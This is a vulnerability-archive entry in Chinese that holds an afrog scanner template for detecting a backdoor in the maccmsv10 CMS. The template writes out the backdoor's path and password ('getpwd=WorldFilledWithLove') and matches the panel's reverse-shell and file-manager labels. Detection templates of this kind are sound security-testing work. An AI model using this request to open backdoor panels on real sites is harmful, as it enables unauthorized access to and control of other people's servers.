---
title: 'maccmsv10-backdoor: Maccmsv10 Backdoor'
cve: ''
severity: 高危
type: ''
vendor: ''
product: maccmsv10
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/maccmsv10-backdoor.yaml
biupoc_url: https://poc.biu.life/ti/-KyrErqSv75xCJ16aad6TF3AydkQqE_T7MQH3z74rgyz05RIs3osPCWEFo1uehs1jWg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/maccmsv10-backdoor.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.2.2
- https://www.maccms.la/guide/security
- https://github.com/projectdiscovery/nuclei-templates/commits?after=9ca3b359a4a6d5768ae4c6643fa2863b7a60c3fc+34
- https://www.ddosi.org/afrog/
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/macCMS/maccms_v10%E5%AD%98%E5%9C%A8CSRF%E6%BC%8F%E6%B4%9E%E5%8F%AF%E5%A2%9E%E5%8A%A0%E4%BB%BB%E6%84%8F%E8%B4%A6%E5%8F%B7/
---

# maccmsv10-backdoor: Maccmsv10 Backdoor

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-KyrErqSv75xCJ16aad6TF3AydkQqE_T7MQH3z74rgyz05RIs3osPCWEFo1uehs1jWg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：maccmsv10
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Maccmsv10 Backdoor

## PoC

```yaml
id: maccmsv10-backdoor

info:
  name: Maccmsv10 Backdoor
  author: FiveAourThe
  severity: critical
  description: |-
    Maccmsv10 Backdoor
  tags: maccmsv10,backdoor
  created: 2025/03/27

rules:
  r0:
    request:
      method: POST
      path: /extend/Qcloud/Sms/Sms.php
      body: getpwd=WorldFilledWithLove
    expression: response.status == 200 && response.body.bcontains(b"扫描后门") && response.body.bcontains(b"反弹端口") && response.body.bcontains(b"文件管理")
expression: r0()
```

独立文件：[`pocs/2025/2025_maccmsv10-backdoor-maccmsv10-backdoor.yaml`](../../pocs/2025/2025_maccmsv10-backdoor-maccmsv10-backdoor.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/maccmsv10-backdoor.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/maccmsv10-backdoor.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.2.2
- https://www.maccms.la/guide/security
- https://github.com/projectdiscovery/nuclei-templates/commits?after=9ca3b359a4a6d5768ae4c6643fa2863b7a60c3fc+34
- https://www.ddosi.org/afrog/
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/macCMS/maccms_v10%E5%AD%98%E5%9C%A8CSRF%E6%BC%8F%E6%B4%9E%E5%8F%AF%E5%A2%9E%E5%8A%A0%E4%BB%BB%E6%84%8F%E8%B4%A6%E5%8F%B7/
